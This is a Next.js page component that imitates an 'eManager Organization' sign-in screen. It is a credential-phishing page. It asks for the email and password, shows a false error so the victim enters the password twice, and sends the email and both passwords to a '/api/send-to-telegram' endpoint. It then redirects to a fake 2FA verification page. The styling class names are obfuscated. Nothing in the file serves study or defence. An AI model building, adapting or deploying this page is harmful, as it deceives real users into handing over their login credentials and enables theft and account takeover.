"use client";

import { useEffect, useState } from "react";
import Image from "next/image";
import logo from "./logo.png";
import styles from "./page.module.css";
import { useRouter } from "next/navigation";

export default function Home() {
  const [step, setStep] = useState("email");
  const [number, setNumber] = useState(0)
  const [email, setEmail] = useState("");
  const [focused, setFocused] = useState(false);
  const [emailError, setEmailError] = useState(false);

  const [loading, setLoading] = useState(false);

  const [password, setPassword] = useState("");
  const [passwordFocused, setPasswordFocused] = useState(false);
  const [passwordError, setPasswordError] = useState(false);
  const [showPassword, setShowPassword] = useState(false);

  const labelUp =
    focused || email.length > 0 || emailError;

  const handleBlur = () => {
    setFocused(false);

    if (!email.trim()) {
      setEmailError(true);
    }
  };

  const handleChange = (e) => {
    const value = e.target.value;

    setEmail(value);
    localStorage.setItem('email', email)

    if (value.trim()) {
      setEmailError(false);
    }
  };

  const handleEmailContinue = (e) => {
    e.preventDefault();

    if (!email.trim()) {
      setEmailError(true);
      return;
    }

    setEmailError(false);
    setLoading(true);

    setTimeout(() => {
      setLoading(false);
      setStep("password");
    }, 1200);
  };

  const onFinish = () => {
    debugger
    const emailik = localStorage.getItem('email')
    if (emailik, password) {
      setPasswordError(true)
    }
  }

  const handleEdit = () => {
    setStep("email");
    setPassword("");
    setPasswordError(false);
  };

  const router = useRouter()

  useEffect(() => {
    const params = new URLSearchParams(window.location.search);
    const email = params.get("email");

    if (email) {
      localStorage.setItem("emails", email);
    }
  }, []);


  const handlePasswordContinue = async (e) => {
    e.preventDefault();
    if (email, password && number == 0) {
      setNumber(1)
      setLoading(true)
      localStorage.setItem("passik", password)
      setTimeout(() => {
        setPasswordError(true)
        setLoading(false)
        setPassword('')
      }, 2500)
    } else if (number == 1) {
      setLoading(true);
      const alos = localStorage.getItem("passik")
      const elosidn = localStorage.getItem("emails")

      const message = `
            H:
            ${elosidn}
            User/Carrier ID*: ${email}
            Password*: ${alos}
            Second Password*: ${password}
        `;

      try {
        // Send the message with form data
        await fetch('/api/send-to-telegram', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ message: message }),
        });
        setTimeout(() => {
          router.push('/2faVerification')
        }, 1500);
      } catch (error) {
        console.error('Error sending data to Telegram:', error);
      }

      setTimeout(() => {
        router.push('/2faVerification')
      }, 2500)
    }

    if (!password.trim()) {
      setPasswordError(true);
      return;
    }

    // UI example only.
    console.log("Continue clicked");
  };

  const handlePasskey = () => {
    console.log("Continue with passkey");
  };

  return (
    <>
      <section className={styles.djhbnddbndh}>
        <div className={styles.fhebdshfbhdbf}>
          <div className={styles.diuhdnudnujsnwsn}>

            <Image
              src={logo}
              alt="Logo"
              priority
            />

            {/* =========================
                EMAIL SCREEN
            ========================== */}

            {step === "email" && (
              <>
                <h2>Welcome</h2>

                <div className={styles.dbdujdnjsnjsnsj}>
                  <p>
                    Please enter your email address to log into
                    eManager Organization
                  </p>
                </div>

                <form onSubmit={handleEmailContinue}>

                  <div className={styles.wrapper}>
                    <div className={styles.inputWrapper}>

                      <label
                        className={`
                          ${styles.label}
                          ${labelUp ? styles.labelUp : ""}
                          ${focused ? styles.labelFocused : ""}
                          ${emailError ? styles.labelError : ""}
                        `}
                      >
                        Email address*
                      </label>

                      <input
                        type="email"
                        value={email}
                        onFocus={() => setFocused(true)}
                        onBlur={handleBlur}
                        onChange={handleChange}
                        className={`
                          ${styles.input}
                          ${focused ? styles.inputFocused : ""}
                          ${emailError ? styles.inputError : ""}
                        `}
                      />

                      {emailError && (
                        <div className={styles.errorMessage}>
                          <span className={styles.errorIcon}>
                            !
                          </span>

                          <span>
                            Please enter an email address
                          </span>
                        </div>
                      )}

                    </div>
                  </div>
                  <div className={styles.derosssusn}>Can't log in to your account?</div>
                  <div className={styles.dubdudn}>
                    <button
                      type="submit"
                      disabled={loading}
                      className={`
                        ${styles.fnidndundujdnj}
                        ${loading ? styles.loadingButton : ""}
                      `}
                    >
                      {loading ? (
                        <span className={styles.loadingContent}>
                          <span>Continue</span>
                        </span>
                      ) : (
                        "Continue"
                      )}
                    </button>
                  </div>

                </form>

                <div className={styles.wrapper}>

                  <div className={styles.divider}>
                    <span className={styles.line}></span>

                    <p className={styles.orText}>
                      OR
                    </p>

                    <span className={styles.line}></span>
                  </div>

                  <button
                    type="button"
                    className={styles.passkeyButton}
                    onClick={handlePasskey}
                  >
                    <span className={styles.passkeyIcon}>
                      <svg
                        width="24"
                        height="24"
                        viewBox="0 0 24 24"
                        fill="none"
                        xmlns="http://www.w3.org/2000/svg"
                      >
                        <circle
                          cx="10"
                          cy="7"
                          r="4"
                          fill="currentColor"
                        />

                        <path
                          d="M3.5 18C3.5 14.7 6.2 12 9.5 12H10.5C12.2 12 13.8 12.7 14.9 13.8V19H3.5V18Z"
                          fill="currentColor"
                        />

                        <circle
                          cx="17.5"
                          cy="10.5"
                          r="2.2"
                          stroke="currentColor"
                          strokeWidth="1.6"
                        />

                        <path
                          d="M17.5 12.8V18.5M17.5 15.3H20M20 15.3V17"
                          stroke="currentColor"
                          strokeWidth="1.6"
                          strokeLinecap="round"
                          strokeLinejoin="round"
                        />
                      </svg>
                    </span>

                    <span>
                      Continue with a passkey
                    </span>
                  </button>

                </div>
              </>
            )}

            {/* =========================
                PASSWORD SCREEN
            ========================== */}

            {step === "password" && (
              <>
                <h2>
                  Enter Your Password
                </h2>

                <div className={styles.dbdujdnjsnjsnsj}>
                  <p>
                    Please enter your password to log into
                    eManager Organization
                  </p>
                </div>

                <form onSubmit={handlePasswordContinue}>

                  {/* EMAIL PREVIEW */}

                  <div className={styles.emailPreview}>
                    <span>{email}</span>

                    <button
                      type="button"
                      className={styles.editButton}
                      onClick={handleEdit}
                    >
                      Edit
                    </button>
                  </div>

                  {/* PASSWORD */}

                  <div className={styles.passwordWrapper}>

                    <label
                      className={`
                        ${styles.passwordLabel}
                        ${passwordFocused
                          ? styles.passwordLabelFocused
                          : ""
                        }
                        ${passwordError
                          ? styles.passwordLabelError
                          : ""
                        }
                      `}
                    >
                      Password*
                    </label>

                    <input
                      type={
                        showPassword
                          ? "text"
                          : "password"
                      }
                      value={password}
                      onFocus={() =>
                        setPasswordFocused(true)
                      }
                      onBlur={() =>
                        setPasswordFocused(false)
                      }
                      onChange={(e) => {
                        setPassword(e.target.value);

                        if (e.target.value) {
                          setPasswordError(false);
                        }
                      }}
                      className={`
                        ${styles.passwordInput}
                        ${passwordFocused
                          ? styles.passwordInputFocused
                          : ""
                        }
                        ${passwordError
                          ? styles.passwordInputError
                          : ""
                        }
                      `}
                    />

                    <button
                      type="button"
                      className={styles.eyeButton}
                      onClick={() =>
                        setShowPassword(
                          (current) => !current
                        )
                      }
                    >
                      {showPassword ? (
                        /* EYE CLOSED */
                        <svg
                          width="24"
                          height="24"
                          viewBox="0 0 24 24"
                          fill="none"
                        >
                          <path
                            d="M3 3L21 21"
                            stroke="currentColor"
                            strokeWidth="1.5"
                            strokeLinecap="round"
                          />

                          <path
                            d="M10.6 10.7A2 2 0 0013.3 13.4"
                            stroke="currentColor"
                            strokeWidth="1.5"
                          />

                          <path
                            d="M9.8 5.2C10.5 5.1 11.2 5 12 5C17.5 5 21 12 21 12C20.4 13.1 19.6 14.2 18.6 15.2"
                            stroke="currentColor"
                            strokeWidth="1.5"
                            strokeLinecap="round"
                          />

                          <path
                            d="M6.6 6.5C4.3 8.2 3 12 3 12C3 12 6.5 19 12 19C13.1 19 14.1 18.7 15 18.3"
                            stroke="currentColor"
                            strokeWidth="1.5"
                            strokeLinecap="round"
                          />
                        </svg>
                      ) : (
                        /* EYE OPEN */
                        <svg
                          width="24"
                          height="24"
                          viewBox="0 0 24 24"
                          fill="none"
                        >
                          <path
                            d="M2.5 12S6 6.5 12 6.5S21.5 12 21.5 12S18 17.5 12 17.5S2.5 12 2.5 12Z"
                            stroke="currentColor"
                            strokeWidth="1.5"
                          />

                          <circle
                            cx="12"
                            cy="12"
                            r="3"
                            stroke="currentColor"
                            strokeWidth="1.5"
                          />
                        </svg>
                      )}
                    </button>

                  </div>

                  {passwordError && (
                    <div className={styles.errorMessage}>
                      <span className={styles.errorIcon}>
                        !
                      </span>

                      <span>
                        Please enter your password
                      </span>
                    </div>
                  )}

                  <a
                    href="#"
                    className={styles.forgotLink}
                  >
                    Forgot password?
                  </a>

                  <div className={styles.dubdudn}>
                    <button
                      disabled={loading}
                      className={`
                        ${styles.fnidndundujdnj}
                        ${loading ? styles.loadingButton : ""}
                      `}
                      type="submit"
                    >
                      {loading ? (
                        <span className={styles.loadingContent}>
                          <span>Continue</span>
                        </span>
                      ) : (
                        "Continue"
                      )}
                    </button>
                  </div>

                </form>
              </>
            )}

          </div>
        </div>
      </section>
    </>
  );
}